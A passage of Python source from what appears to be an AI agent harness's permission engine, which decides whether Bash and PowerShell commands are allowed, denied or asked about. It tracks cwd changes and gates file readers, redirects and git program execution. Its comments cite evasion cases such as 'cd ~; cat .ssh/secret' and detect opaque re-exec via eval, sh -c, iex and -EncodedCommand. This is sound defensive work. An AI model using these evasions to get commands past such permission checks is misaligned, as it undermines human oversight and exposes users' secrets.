            return Decision("deny", "denied by rule 'Bash' (whole tool)", source=deny_bare[0].source, matched_rule=deny_bare[0])
        hit = bash_deny_or_ask_matches(command, [r for r in bash_rules(self.deny_rules) if r.kind in ("exact", "prefix", "glob")])
        if hit is not None:
            return Decision("deny", f"denied by rule {hit.raw!r}", source=hit.source, matched_rule=hit)
        # vibes/review.md finding 10 (Bash half): a Read DENY path rule
        # also gates Bash file-READER commands -- `Read(.env)` denied means
        # `cat .env` must not sail through on the same file. Judged against
        # the LIVE cwd (finding 7) so `cd ~; cat .ssh/secret` can't rebase
        # its way past it.
        read_deny = self._bash_read_deny_hit(command)
        if read_deny is not None:
            return Decision("deny", f"denied by rule {read_deny.raw!r} (a Bash file-reader reaching a Read-denied path)",
                            source=read_deny.source, matched_rule=read_deny)
        # finding 54 (3.3.11.0 security review M2): a redirect-OUT target
        # (> file, &> ...) must be gated by Edit/Write path deny rules
        write_deny = self._bash_write_deny_hit(command)
        if write_deny is not None:
            return Decision("deny", f"denied by rule {write_deny.raw!r} (a Bash redirect-OUT target reaching an Edit/Write-denied path)",
                            source=write_deny.source, matched_rule=write_deny)

        if self.mode != "bypassPermissions":
            ask_bare = [r for r in bash_rules(self.ask_rules) if r.kind == "bare"]
            if ask_bare:
                return self._resolve_ask("Bash", tool_input, None, ask_bare[0])
            hit = bash_deny_or_ask_matches(command, [r for r in bash_rules(self.ask_rules) if r.kind in ("exact", "prefix", "glob")])
            if hit is not None:
                return self._resolve_ask("Bash", tool_input, None, hit)
            # vibes/review.md finding 2: `eval`/`sh -c`/`bash -c` re-execute
            # a string this engine cannot scan. When ANY Bash deny/ask rule
            # exists (the user expressed a contract the matcher must hold),
            # an opaque re-exec is asked about -- in auto mode with NO such
            # rules nothing changes (still allowed, no new friction).
            if deny_bare or bash_rules(self.deny_rules) or bash_rules(self.ask_rules) or ask_bare:
                if _is_opaque_reexec(command):
                    return self._resolve_ask(
                        "Bash", tool_input, None,
                        Rule(tool="Bash", kind="exact", value="<opaque re-exec>",
                             raw="Bash(eval|sh -c|bash -c) -- opaque to the deny matcher"))
            # finding 10 (ask half): Read ASK path rules get the same Bash
            # reader treatment as deny ones.
            read_ask = self._bash_read_deny_hit(command, action="ask")
            if read_ask is not None:
                return self._resolve_ask("Bash", tool_input, None, read_ask)
            # 3.6.0.48 (A3, L1086): and Edit ASK path rules the same treatment as Edit deny ones for its writes
            write_ask = self._bash_write_deny_hit(command, action="ask")
            if write_ask is not None:
                return self._resolve_ask("Bash", tool_input, None, write_ask)

        if self.mode in ("auto", "bypassPermissions"):
            return Decision("allow", "mode allows (no deny/ask rule matched)", source="mode")

        allow_bare = [r for r in bash_rules(self.allow_rules) if r.kind == "bare"]
        allow_patterned = [r for r in bash_rules(self.allow_rules) if r.kind in ("exact", "prefix", "glob")]
        git_runs = self._git_runs_repo_program(command)  # 3.6.0.46 perms:P5
        if allow_bare or bash_allow_matches(command, allow_patterned, git_read_only=not git_runs):
            # vibes/review.md finding 9: plan mode's write ban runs BEFORE
            # allow rules -- an allow rule for `Bash(npm:*)` must not let
            # `npm install` write in plan mode (the mode table alone was
            # consulted too late, after the allow hit).
            if self.mode == "plan" and (git_runs or not _bash_command_all_segments_readonly(command)):
                return Decision("deny", plan_mode_refusal("this Bash command"), source="mode")
            # 3.6.0.48 Q12: a command the read-only list passed (no rule of the person's names it) that reads outside
            # the working folders is decided as the Read tool's read there
            if not allow_bare and self._bash_reads_outside(command, allow_patterned):
                return self._mode_table_decision("Bash", tool_input, None, category="read_outside")
            return Decision("allow", "allowed by an explicit Bash rule", source="rules")

        return self._mode_table_decision("Bash", tool_input, None)

    # ---- PowerShell gets the same segment-split treatment (finding 1) -----

    def _decide_powershell(self, tool_input: dict) -> Decision:
        command = _str_field(tool_input, "command")
        ps_rules = lambda rs: [r for r in rs if r.tool == "PowerShell"]  # noqa: E731

        deny_bare = [r for r in ps_rules(self.deny_rules) if r.kind == "bare"]
        if deny_bare:
            return Decision("deny", "denied by rule 'PowerShell' (whole tool)", source=deny_bare[0].source, matched_rule=deny_bare[0])
        hit = powershell_deny_or_ask_matches(command, [r for r in ps_rules(self.deny_rules) if r.kind in ("exact", "prefix", "glob")])
        if hit is not None:
            return Decision("deny", f"denied by rule {hit.raw!r}", source=hit.source, matched_rule=hit)
        # 3.3.14.0 R2 (REVIEW #13, PERMS-7): Read / Edit path rules gate PowerShell's readers and writers as they
        # gate Bash's (permissions_ps.py)
        from halo_harness import permissions_ps as _pw
        read_deny = _pw.read_hit(self, command)
        if read_deny is not None:
            return Decision("deny", f"denied by rule {read_deny.raw!r} (a PowerShell reader reaching a Read-denied path)",
                            source=read_deny.source, matched_rule=read_deny)
        write_deny = _pw.write_hit(self, command)
        if write_deny is not None:
            return Decision("deny", f"denied by rule {write_deny.raw!r} (a PowerShell writer reaching an Edit/Write-denied "
                            "path)", source=write_deny.source, matched_rule=write_deny)

        if self.mode != "bypassPermissions":
            read_ask = _pw.read_hit(self, command, action="ask")
            if read_ask is not None:
                return self._resolve_ask("PowerShell", tool_input, None, read_ask)
            write_ask = _pw.write_hit(self, command, action="ask")  # 3.6.0.48 (L1086a): the person's Edit ask rule
            if write_ask is not None and self.mode != "plan":  # plan's write ban stays first, as on the tag
                return self._resolve_ask("PowerShell", tool_input, None, write_ask)
            ask_bare = [r for r in ps_rules(self.ask_rules) if r.kind == "bare"]
            if ask_bare:
                return self._resolve_ask("PowerShell", tool_input, None, ask_bare[0])
            hit = powershell_deny_or_ask_matches(command, [r for r in ps_rules(self.ask_rules) if r.kind in ("exact", "prefix", "glob")])
            if hit is not None:
                return self._resolve_ask("PowerShell", tool_input, None, hit)
            # finding 12: `iex ...` / `powershell -EncodedCommand ...` run a
            # string the matcher cannot scan. When the user wrote ANY
            # PowerShell deny/ask rule it is asked about (same contract as
            # Bash's `eval`); with no such rule nothing changes.
            if deny_bare or ps_rules(self.deny_rules) or ps_rules(self.ask_rules) or ask_bare:
                if any(_pa.is_opaque(c) for c in ps_candidates(command)):
                    return self._resolve_ask(
                        "PowerShell", tool_input, None,
                        Rule(tool="PowerShell", kind="exact", value="<opaque re-exec>",
                             raw="PowerShell(iex|-EncodedCommand) -- opaque to the deny matcher"))

        if self.mode in ("auto", "bypassPermissions"):
            return Decision("allow", "mode allows (no deny/ask rule matched)", source="mode")

        # review item 91: the plan-mode ban runs BEFORE allow rules here too
        # (there is no PowerShell read-only list, so it covers every call --
        # the mode table already denies PowerShell in plan mode without rules).
        if self.mode == "plan":
            return Decision("deny", plan_mode_refusal("PowerShell"), source="mode")
        allow_bare = [r for r in ps_rules(self.allow_rules) if r.kind == "bare"]
        allow_patterned = [r for r in ps_rules(self.allow_rules) if r.kind in ("exact", "prefix", "glob")]
        if allow_bare or powershell_allow_matches(command, allow_patterned):  # round four: every command of it
            return Decision("allow", "allowed by an explicit PowerShell rule", source="rules")

        return self._mode_table_decision("PowerShell", tool_input, None)

    def _resolve_ask(self, tool_name: str, tool_input: dict, tool, hit: Rule) -> Decision:
        if self.mode == "dontAsk":
            return Decision("deny", f"dontAsk mode converts ask to deny (matched {hit.raw!r})", source=hit.source, matched_rule=hit)
        # review finding 3: `suggest_rule` is computed for EVERY ask
        # outcome now, not just the print-mode denial path -- an
        # interactive PermissionCard's "2 Yes, session"/"3 Yes, always"
        # need it to learn/write anything at all (the old code left every
        # interactive `Decision("ask", ...)` with `suggested_rule=None`).
        suggestion = self.suggest_rule(tool_name, tool_input)
        if self.print_mode:
            reason = f"matched ask rule {hit.raw!r}"
            denial = {"tool_name": tool_name, "tool_input": tool_input, "reason": reason, "suggested_rule": suggestion}
            return Decision("deny", reason + " -- no interactive prompt in print mode", source=hit.source,
                             matched_rule=hit, suggested_rule=suggestion, permission_denial=denial)
        return Decision("ask", f"matched ask rule {hit.raw!r}", source=hit.source, matched_rule=hit,
                         suggested_rule=suggestion)

    # ---- the mode table (only reached once no deny/ask/allow rule fired) --

    def _categorize(self, tool_name: str, tool_input: dict, tool) -> str:
        if tool_name == "Read":
            path_str = tool.permission_content(tool_input) if tool is not None else _str_field(tool_input, "file_path")
            target = self._resolve_target_path(path_str)
            return "read_in_workdir" if (target is None or self._in_working_dirs(target)) else "read_outside"
        if tool_name in ("Glob", "Grep"):
            target = self._resolve_target_path(_str_field(tool_input, "path"))
            pattern = _str_field(tool_input, "pattern") if tool_name == "Glob" else ""
            if pattern:  # 3.6.0.26 H: a Glob is rated by where its pattern reaches (`..`, an absolute pattern)
                from halo_harness.tools.glob_tool import pattern_root
                target = pattern_root(target or self.cwd, pattern)
            return "read_in_workdir" if (target is None or self._in_working_dirs(target)) else "read_outside"
        if tool_name == "Bash":
            command = _str_field(tool_input, "command")
            if _bash_command_all_segments_readonly(command) and not self._git_runs_repo_program(command):
                return "read_outside" if self._bash_reads_outside(command) else "readonly_bash"  # 3.6.0.48 Q12
            if self._bash_is_edit_like_in_workdir(command):
                return "edit_write_in_workdir"
            return "other"
        if tool_name in ("Edit", "Write", "NotebookEdit"):
            # P2 (vibes/review.md): NotebookEdit's input carries
            # `notebook_path`, not `file_path` -- reading file_path made
            # every notebook edit categorize as "other", so acceptEdits
            # always asked for them.
            _path_key = "notebook_path" if tool_name == "NotebookEdit" and tool_input.get("notebook_path") else "file_path"
            target = self._resolve_target_path(tool_input.get(_path_key, ""))
            # H6 scope C: plan mode's ONE writable path -- checked BEFORE
            # the ordinary in-workdir test so it wins even though the plan
            # file normally lives OUTSIDE cwd (~/.claude/plans/...), which
            # would otherwise categorize as "other" (denied in every mode
            # that matters here anyway, but plan_file_write is the honest
            # category name and the one _MODE_TABLE row that allows it).
            if self.mode == "plan" and self.plan_file is not None and target is not None:
                try:
                    if target.resolve() == self.plan_file.resolve():
                        return "plan_file_write"
                except OSError:
                    pass
            # 3.6.0.46 perms:P5: git runs .git/config, .git/hooks -- acceptEdits asks; every other mode decides (and
            # words) it as on the tag
            if self.mode == "acceptEdits" and target is not None and _in_git_folder(target):
                return "other"
            return "edit_write_in_workdir" if (target is not None and self._in_working_dirs(target)) else "other"
        if tool_name in READ_TOOL_NAMES:
            return "read_tool"
        if tool_name in WEB_READ_TOOL_NAMES:
            return "web_read"
        if tool_name == "Browser":  # 3.6.0.6 W: a look is a web read; a press, a key, a script changes something
            action = _str_field(tool_input, "action")  # 3.6.0.46 LF-1: a look at a javascript:/data:/... address too
            if action in ("open", "read", "screenshot") and \
                    browser_address_kind(browser_address(tool_input, tool))[0] == "other":
                return "other"
            return "web_read" if action in BROWSER_READS else "other"
        if tool_name.startswith("mcp__") and bool(getattr(tool, "is_read_only", False)):
            return "read_tool"
        return "other"

    def _git_runs_repo_program(self, command: str) -> bool:
        """3.6.0.46 perms:P5: a git segment of `command` runs where the repository's own config names a program
        (perm_gitconfig), or where the engine cannot tell which repository it is (an unknown cwd)."""
        # 3.6.0.48 (FIX2-B): no early return on the raw text: `g''h`, `'g'h`, `g\h` are `gh` to the shell and here
        from halo_harness.perm_gitconfig import repo_config_runs_program
        units = [(seg, cwd) for seg, cwd in self._bash_read_units(command, self._bash_start())
                 if _is_git_segment(seg, ("git", "gh"))]
        known = {seg for seg, cwd in units if cwd is not None}
        for seg, cwd in units:
            tokens = _tokenize_loose(seg)
            at = next((i for i, t in enumerate(tokens) if _is_git_segment(t, ("git", "gh"))), len(tokens))
            sub = tokens[at + 1] if at + 1 < len(tokens) else ""
            remote = sub not in _GIT_LOCAL_SUBS  # 3.6.0.46 r2 (R1/R2): a remote contact, or one Halo cannot name
            if _is_git_segment(tokens[at] if at < len(tokens) else "", ("gh",)):
                remote = False  # 3.6.0.48 B1: gh's own git reads the repo (branch, remotes); GitHub is gh's API
            elif sub == "remote":  # r3: `git remote [-v]` and `git remote show -n` list the config, contact nothing
                remote = _git_remote_contacts(tokens[at + 2:])
            elif any(len(t) >= 4 and "--filters".startswith(t) for t in tokens[at + 1:]):
                # review own-git#1: `cat-file --filters` runs the user's git-lfs smudge, which downloads a missing
                # object through the folder's ssh, askpass, helper. 3.6.0.48 (the pre-release reading): also cut
                # short as git's parse-options takes it (`--filt`, `--filter`; `--f` alone git refuses as ambiguous)
                remote = True
            if (cwd is None and seg not in known) or (cwd is not None and repo_config_runs_program(cwd, remote)):
                return True
            if any(t.startswith("XDG_CONFIG_HOME=") for t in tokens[:at]):  # a user config the line names (r2 item 4)
                return True
        return False

    _CD_OPT_RE = re.compile(r"-[LPe@]+")

    @classmethod
    def _cd_destination(cls, args: list, cur: "Optional[Path]", *, pushd: bool = False) -> "Optional[Path]":
        """review item 2: where `cd ARGS` / `pushd ARGS` leaves the shell,
        given the cwd before it (None = unknown). Option words (`-L`, `-P`,
        `-e`, `-@`, `--`) are skipped; no operand is $HOME for cd (a bare
        `pushd` swaps the stack: unknown); `-`, `+N`/`-N`, `$VAR`, an unknown
        `~user` and anything relative to an unknown cwd are unknown. `~` resolves to
        the real machine home, the same `~` the shell expands."""
        i = 0
        while i < len(args) and args[i].startswith("-") and args[i] != "-":
            if args[i] == "--":
                i += 1
                break
            if not cls._CD_OPT_RE.fullmatch(args[i]):
                return None
            i += 1
        if i >= len(args):
            return None if pushd else Path.home()
        dest = _ps.expand_pwd_token(_ps.expand_home_token(args[i]), cur)
        if dest == "-" or dest.startswith("~") or "$" in dest or "`" in dest:
            return None
        if pushd and re.fullmatch(r"[+-]\d+", dest):
            return None
        # 3.6.0.46 perms:P4 (r2): on Windows Git Bash's `/`, `/usr`, `/tmp` are its own folders, not the drive's,
        # and a climb past the drive's root goes on to them: where the shell is then is unknown
        if _ps.bash_mount_path(dest) or _ps.bash_climb_leaves_drive(dest, cur):
            return None
        bash_reading = _ps.bash_mount_relative_path(dest, cur) if cur is not None else None
        if cur is not None:  # 3.6.0.46 perms:P4: Git Bash's `..` climbs past the drive's root
            dest = _ps.bash_relative_drive_path(dest, cur) or dest
        p = Path(dest)
        if p.is_absolute():
            return p
        if bash_reading is not None and not _ps.same_path(bash_reading, cur / p):
            return None  # 3.6.0.48 (A2, M1): from %TEMP% (`/tmp/x`) Git Bash's `../../c/y` is `C:/y`: unknown
        return (cur / p) if cur is not None else None

    def _bash_cwd_walk(self, command: str, start, _depth: int = 0) -> "tuple[list, Optional[Path]]":
        """vibes/review.md finding 7 + review item 2: [(segment, cwd in
        effect for it)] for every segment of `command`, and the cwd after the
        last one. `cd`/`pushd` move it (bare `cd` is $HOME, option words are
        skipped), `popd` makes it unknown (None), and a `{ ...; }` group's
        own `cd` carries out of the group while a `( ... )` subshell's does
        not. Callers treat None as unknown -- never as the project cwd.
        3.6.0.48 review (bash-rules#1, #6): where the shell may be in one of a few KNOWN folders (a `cd` after `&&` or
        before `||`, in an `if`/`case` branch), the segment gets one pair per folder, so that a rule matching from
        either matches and a read is inside only when it is inside from each; the cwd after the last segment is None
        when it is not one folder (a group's walk, `_depth` > 0, returns the tuple of them)."""
        command = _join_bash_continuations(command)  # bash-reads#0: bash deletes a backslash-newline first
        pairs: list = []
        union = self._walk_union
        cur = None if start is None else (tuple(start) if isinstance(start, tuple) else (start,))
        born: list = []  # 3.6.0.48 L934: which segments begin inside a `#` comment
        seps: list = []  # 3.6.0.48 (FIX2-A): the separator after each segment
        segments = _split_bash(command, opener_scan=True, comment_born=born, seps=seps)[0]
        heads = [self._walk_tokens(seg) for seg in segments]
        # 3.6.0.48 (FIX2-A, L934): a `cd` bash may not run, or runs in a subshell, does not move the shell for sure:
        # after `false && cd X`, an `if`/`case`/loop body's `cd` or a list sent to the background with `&`, the shell
        # is where it was or (when the two may differ) not known; a pipeline's `cd` moves nothing (its last stage's
        # may, with `shopt -s lastpipe`: not known). Review (#6): an and-or list keeps where the shell is when its
        # last pipeline succeeded (`ok`) and failed (`fail`); a `cd` is taken to succeed unless a `||` follows it.
        # Review (#1): an `else`/`elif` runs where the `if`'s condition left the shell when it failed (a `cd` right
        # before `then`, `||` or after `!` may fail).
        compounds: list = []  # open if/case/loop: [closer, cwd at its start, a `cd` in it, cwd after its condition,
        #                        the cwds its finished branches ended in, an `else` seen]
        list_start, prev_sep, at = cur, "", cur
        ok = fail = cur
        pipe: tuple = ("", None)  # the `&&`/`||` before the pipeline in progress, and the cwds it carries past it
        for k, (seg, in_comment) in enumerate(zip(segments, born)):
            sep = seps[k] if k < len(seps) else ""
            if prev_sep == "&&":
                at, pipe = ok, ("&&", fail)
            elif prev_sep == "||":
                at, pipe = fail, ("||", ok)
            elif prev_sep not in ("|", "|&"):  # a new and-or list (a pipeline's next stage runs where the first did)
                at, pipe, list_start = cur, ("", None), cur
            at = at or None
            prev_sep = sep
            tokens = heads[k]
            opener = tokens[0] if tokens else ""
            while tokens and (_ENV_ASSIGN_ANY_RE.match(tokens[0]) or tokens[0] in _ps.CONTROL_WORDS
                              or tokens[0] in ("for", "select", "case")):
                tokens = self._walk_skip_compound_head(tokens)
            closer = tokens[0] if tokens else ""
            negated = "!" in heads[k][:len(heads[k]) - len(tokens)]
            if opener in self._WALK_OPENERS and not in_comment:
                compounds.append([self._WALK_OPENERS[opener], at, False, at, [], False])
                if opener in ("while", "until", "for", "select") and self._walk_loop_moves(heads, k):
                    at = None  # a loop's `cd`: its body runs again where the last pass left it
            elif compounds and not in_comment and opener == "then" and compounds[-1][0] == "fi":
                at, compounds[-1][3] = ok or None, fail  # the condition succeeded; an `elif`/`else` runs where it failed
            elif compounds and not in_comment and (opener in ("else", "elif") or (
                    compounds[-1][0] == "esac" and tokens and tokens[0].endswith(")"))):
                top = compounds[-1]
                top[4].append(cur)  # the branch before it ended there
                if opener in ("else", "elif"):
                    at, top[5] = top[3], top[5] or opener == "else"
                else:  # another pattern: where the case began, or (`;&`, `;;&`) on from the branch before
                    at = union(top[1], cur) if k > 0 and seps[k - 1] in (";&", ";;&") else top[1]
                    tokens = tokens[1:]
            res, closed = None, False
            if tokens and compounds and closer == compounds[-1][0] and not in_comment:
                _closer, entry, moved, cond, ends, has_else = compounds.pop()
                if _closer == "done":
                    res = None if moved else entry
                else:  # the end of any branch, or where the condition (or the case's word) left it with none taken
                    res = union(at, *ends, entry if _closer == "esac" else (() if has_else else cond))
                at = union(entry, at)  # a redirection of the compound opens where it began
                list_start, closed = entry, True
                tokens = []
            pairs.extend((seg, c) for c in (at if at is not None else (None,)))
            while tokens and tokens[0] in ("builtin", "command") and tokens[1:2] and \
                    not tokens[1].startswith(("-v", "-V")):  # 3.6.0.48 (FIX2-A, Q12): `builtin cd X` is `cd X`
                tokens = tokens[2:] if tokens[1] == "-p" else tokens[1:]
            res_ok = res_fail = res if closed else at
            if not tokens:
                pass
            elif in_comment and (tokens[0] in ("cd", "pushd", "popd") or seg.lstrip().startswith("{")):
                res_ok = res_fail = None  # 3.6.0.48 L934: bash does not run a comment's `cd`: where the shell is is not known
            elif tokens[0] in ("cd", "pushd", "popd") or (seg.lstrip().startswith("{") and _depth < 4):
                if tokens[0] in ("cd", "pushd"):
                    after = self._walk_cd(tokens[1:], at, tokens[0] == "pushd")
                elif tokens[0] == "popd":
                    after = None
                else:
                    groups = _scan.span_bodies(seg, nested=False)[1]
                    after = self._bash_cwd_walk(groups[0], at, _depth + 1)[1] if groups else at
                for c in compounds:
                    c[2] = True
                if sep in ("|", "|&"):
                    res_ok = res_fail = at  # a pipeline's stage runs in a subshell
                elif k > 0 and seps[k - 1] in ("|", "|&"):
                    res_ok = res_fail = None  # the last stage: `shopt -s lastpipe` runs it in the shell
                elif tokens[0] in ("cd", "pushd"):
                    tested = sep == "||" or negated or (sep in (";", "\n") and heads[k + 1:k + 2] and
                                                        heads[k + 1][:1] == ["then"])
                    res_ok, res_fail = after, (at if tested else ())
                else:
                    res_ok = res_fail = after
            if negated:  # `! cmd`: its status is turned round
                res_ok, res_fail = res_fail, res_ok
            op, carry = pipe
            if op == "&&":
                ok, fail = res_ok, union(carry, res_fail)
            elif op == "||":
                ok, fail = union(carry, res_ok), res_fail
            else:
                ok, fail = res_ok, res_fail
            if sep not in ("&&", "||", "|", "|&"):  # the and-or list ends
                cur = list_start if sep == "&" else (union(ok, fail) or None)  # `&`: it ran in the background
        if _depth > 0:
            return pairs, cur
        return pairs, (cur[0] if cur is not None and len(cur) == 1 else None)

    @staticmethod
    def _walk_union(*sets) -> "Optional[tuple]":
        """3.6.0.48 review (bash-rules#6): the folders of `sets` (tuples of Paths) once, or None when one of them is
        not known (None) or there are more than eight."""
        out: list = []
        for s in sets:
            if s is None:
                return None
            for p in s:
                if not any(_ps.same_path(p, q) for q in out):
                    out.append(p)
        return tuple(out) if len(out) <= 8 else None

    def _walk_cd(self, args: list, at: "Optional[tuple]", pushd: bool) -> "Optional[tuple]":
        """3.6.0.48 review (bash-rules#6): where `cd ARGS` leaves the shell from each folder of `at` (None: unknown)."""
        outs = [self._cd_destination(args, c, pushd=pushd) for c in (at if at is not None else (None,))]
        return None if any(o is None for o in outs) else self._walk_union(tuple(outs))

    # 3.6.0.48 (FIX2-A, L934): the compound commands whose body may not run (or runs more than once), and their end
    _WALK_OPENERS = {"if": "fi", "while": "done", "until": "done", "for": "done", "select": "done", "case": "esac"}

    @staticmethod
    def _walk_tokens(seg: str) -> list:
        return _tokenize_loose(seg)

    @staticmethod
    def _walk_skip_compound_head(tokens: list) -> list:
        """The words of a segment once a leading control word is off: `then cd X` -> `cd X`; `for i in a b` and
        `case x in` are their whole heads (`case x in p) cd X` -> `cd X`, a pattern's `p)` off too)."""
        if tokens[0] in ("for", "select"):
            return []
        if tokens[0] == "case":
            rest = tokens[tokens.index("in") + 1:] if "in" in tokens else []
            return rest[1:] if rest and rest[0].endswith(")") else rest
        return tokens[1:]

    def _walk_loop_moves(self, heads: list, k: int) -> bool:
        """True when a `cd`/`pushd`/`popd` is in the body of the loop that segment `k` opens."""
        depth = 0
        for tokens in heads[k:]:
            words = [t for t in tokens if not _ENV_ASSIGN_ANY_RE.match(t)]
            first = words[0] if words else ""
            if first in self._WALK_OPENERS:
                depth += 1
            if any(w in ("cd", "pushd", "popd") for w in words):
                return True
            if first in ("done", "fi", "esac"):
                depth -= 1
                if depth <= 0:
                    return False
        return False

    def _bash_start(self) -> Path:
        """3.6.0.48 L929: the folder a Bash line starts in: the persistent shell's (`bash_cwd`), as tools/bash.py
        starts the call there; the session's folder when none is set or it no longer exists (tools/bash.py falls back
        to it then)."""
        if self.bash_cwd:
            try:
                live = Path(self.bash_cwd)
                if live.is_dir():
                    return live
            except (OSError, ValueError, TypeError):
                pass
        return self.cwd

    # 3.6.0.48 Q12: the verbs of the read-only list that read the files or folders their operands name (the rest of
    # the list reads none: echo, pwd, which, basename, dirname, tr, df, cd ...); the ones of them that read the folder
    # the shell is in when they name none (a recursive grep too); and the short options whose value is a separate word
    _RO_PATH_VERBS = frozenset({
        "ls", "cat", "head", "tail", "wc", "stat", "grep", "egrep", "fgrep", "diff", "du", "strings", "hexdump", "od",
        "nl", "cut", "column", "tac", "rev", "cmp", "realpath", "readlink", "sha256sum", "sha1sum", "md5sum", "paste",
        "fold", "expand", "unexpand", "fmt", "comm", "tsort", "pr", "find", "git"})
    _RO_CWD_VERBS = frozenset({"ls", "du", "find", "git"})
    _RO_VALUE_OPTS = {
        "grep": {"-A", "-B", "-C", "-m", "-d", "-D"}, "egrep": {"-A", "-B", "-C", "-m", "-d", "-D"},
        "fgrep": {"-A", "-B", "-C", "-m", "-d", "-D"}, "head": {"-n", "-c"}, "tail": {"-n", "-c"},
        "cut": {"-d", "-f", "-c", "-b"}, "du": {"-d", "-B", "-t"}, "ls": {"-I", "-w", "-T"}, "stat": {"-c"},
        "paste": {"-d"}, "column": {"-s", "-c", "-t"}, "fold": {"-w"}, "fmt": {"-w"}, "od": {"-A", "-t", "-j", "-N"},
        "hexdump": {"-n", "-s", "-e"}, "strings": {"-n", "-t"}, "diff": {"-U", "-C"}, "nl": {"-w", "-s", "-b"}}

    def _ro_path_words(self, tokens: list) -> list:
        """3.6.0.48 Q12: the path words of one read-only command (`tokens`, wrappers off): its operands, `.` for one
        that reads the shell's folder when it names none, [] for a verb that reads no file."""
        head = tokens[0].lower()
        head = _EXE_EXT_RE.sub("", head) if os.name == "nt" else head
        if head not in self._RO_PATH_VERBS:
            return []
        values = self._RO_VALUE_OPTS.get(head, ())
        args, skip = [], False
        for t in tokens[1:]:
            if not skip and t in values:
                skip = True
                continue
            skip = False
            args.append(t)
        if head == "find":  # its start folders: the words before the first expression word
            words, i = [], 0
            while i < len(args) and re.fullmatch(r"-[HLP]+|-O\d*|-D", args[i]):
                i += 2 if args[i] == "-D" else 1
            i += 1 if args[i:i + 1] == ["--"] else 0  # 3.6.0.48 (FIX2-A): `find -- X` (GNU find's start folders)
            for a in args[i:]:
                if a.startswith(("-", "(", "!", ")", ",")):
                    break
                words.append(a)
            return words or ["."]
        if head == "git":  # the repository of the folder it runs in; `git diff --no-index a b` reads a and b too
            # 3.6.0.48 (review bash-reads#1): and `git diff a b` without it (git turns --no-index on by itself for a
            # path outside the work tree; a `$` word is left as before, a commit there is common), and the file
            # `git blame --contents F` prints; the subcommand is found after git's own options (`git --no-pager diff`)
            k = 0
            while k < len(args) and args[k].startswith("-"):
                k += 2 if args[k] in ("-C", "-c", "--git-dir", "--work-tree", "--namespace", "--config-env") else 1
            sub, rest = args[k:k + 1], args[k + 1:]
            extra = [a for a in rest if not a.startswith("-") and ("--no-index" in rest or not any(
                ch in a for ch in "$`"))] if sub == ["diff"] else []
            if sub == ["blame"]:
                extra = [v for a, v in zip(rest, rest[1:]) if a == "--contents"] + \
                    [a.split("=", 1)[1] for a in rest if a.startswith("--contents=")]
            if sub == ["ls-remote"]:  # 3.6.0.48 (the pre-release reading): a repository named as a folder is read
                extra = self._ls_remote_paths(rest)
            return ["."] + extra + self._git_path_options(args)
        words = [w for w in self._bash_reader_paths(head, args) if w != "-"]
        if not words and (head in self._RO_CWD_VERBS or self._reader_walks_dirs(head, args)):
            words = ["."]
        return words

    _LS_REMOTE_VALUE_OPTS = frozenset({"-o", "--server-option", "--upload-pack", "--exec", "--sort"})

    @classmethod
    def _ls_remote_paths(cls, rest: list) -> list:
        """3.6.0.48 (the pre-release reading): the folders `git ls-remote <repository> [<patterns>]` names. Its
        repository may be a folder (`git ls-remote ../other`, `file:///srv/x`): git then prints that repository's
        branch and tag names and commit ids. An address of another machine (`https://...`, `host:path`) is no path;
        a remote's name and a pattern are relative words, inside by their text; a `$` word is left as before (as for
        `git diff`)."""
        out, skip = [], False
        for a in rest:
            if skip or a.startswith("-"):
                skip = not skip and a in cls._LS_REMOTE_VALUE_OPTS
                continue
            if any(ch in a for ch in "$`"):
                continue
            if a[:7].lower() == "file://":
                p = a[7:]
                p = p[9:] if p[:10].lower() == "localhost/" else p
                if re.match(r"/[A-Za-z]:[\\/]", p):
                    p = p[1:]  # file:///C:/x
                elif not p.startswith("/") and not re.match(r"[A-Za-z]:[\\/]", p):
                    p = "//" + p  # file://host/share: another machine's share
                out.append(p)
            elif re.match(r"[A-Za-z][A-Za-z0-9+.-]*://", a):
                continue
            elif re.match(r"[^/\\:]+:", a) and not re.match(r"[A-Za-z]:(?:[\\/]|$)", a):
                continue  # host:path, as git reads it (no slash before the colon); `C:/x` and `C:` are a drive's
            else:
                out.append(a)
        return out

    @staticmethod
    def _git_path_options(args: list) -> list:
        """3.6.0.48 (FIX2-A, Q12): the files and folders git's options name: the global `-C DIR`, `--git-dir`,
        `--work-tree`, and `git config`'s `-f FILE` / `--file FILE` (it prints values from any file)."""
        out, i, sub = [], 0, ""
        while i < len(args):
            a = args[i]
            if not sub and not a.startswith("-"):
                sub = a
            elif not sub and a in ("-C", "--git-dir", "--work-tree") and i + 1 < len(args):
                out.append(args[i + 1])
                i += 1
            elif not sub and a.startswith(("--git-dir=", "--work-tree=")):
                out.append(a.split("=", 1)[1])
            elif not sub and a in ("-c", "--namespace", "--exec-path", "--config-env"):
                i += 1
            elif sub == "config" and a in ("-f", "--file", "--blob") and i + 1 < len(args):
                out += [args[i + 1]] if a != "--blob" else []
                i += 1
            elif sub == "config" and a.startswith("--file="):
                out.append(a.split("=", 1)[1])
            elif sub == "config" and a.startswith("-f") and len(a) > 2 and not a.startswith("--"):
                out.append(a[2:])
            i += 1
        return out

    def _ro_fragments(self, command: str, cwd, depth: int = 0):
        """3.6.0.48 Q12: (command, cwd in effect) for every segment of `command` and of the `$( )`, backquote and
        group bodies in it, to the allow side's depth (`_allow_covers`): each command the read-only list may pass."""
        for seg, seg_cwd in self._bash_cwd_walk(command, cwd)[0]:
            yield seg, seg_cwd
            if depth < _ALLOW_DEPTH:
                subs, groups = _scan.span_bodies(seg, nested=False, commands_only=True)
                for body in subs + groups:
                    yield from self._ro_fragments(body, seg_cwd, depth + 1)

    # 3.6.0.48 (review bash-reads#4): names that hold no file's content, inside for this check by their text
    _RO_DEVICE_NAMES = frozenset({"/dev/null", "/dev/zero", "/dev/random", "/dev/urandom", "/dev/stdin", "/dev/stdout",
                                  "/dev/stderr", "/dev/tty"})

    def _read_inside(self, target: Path) -> bool:
        """3.6.0.48 Q12: a path a Bash read may name without a question, as the Read tool reads it: in a working
        folder, in this session's tool-results folder, the plan file in plan mode, or one a Read allow rule of the
        person's covers (a folder: itself, or what is in it)."""
        if target.as_posix() in self._RO_DEVICE_NAMES or self._in_working_dirs(target):
            return True
        try:
            if self.tool_results_dir is not None and target.resolve().is_relative_to(self.tool_results_dir.resolve()):
                return True
            if self.mode == "plan" and self.plan_file is not None and target.resolve() == self.plan_file.resolve():
                return True
            probes = [target] + ([target / "*"] if target.is_dir() else [])
        except (OSError, ValueError):
            probes = [target]
        for p in probes:
            ti = {"file_path": str(p)}
            if self._path_rule_hit(self.allow_rules, "Read", ti, None, action="allow") is not None or \
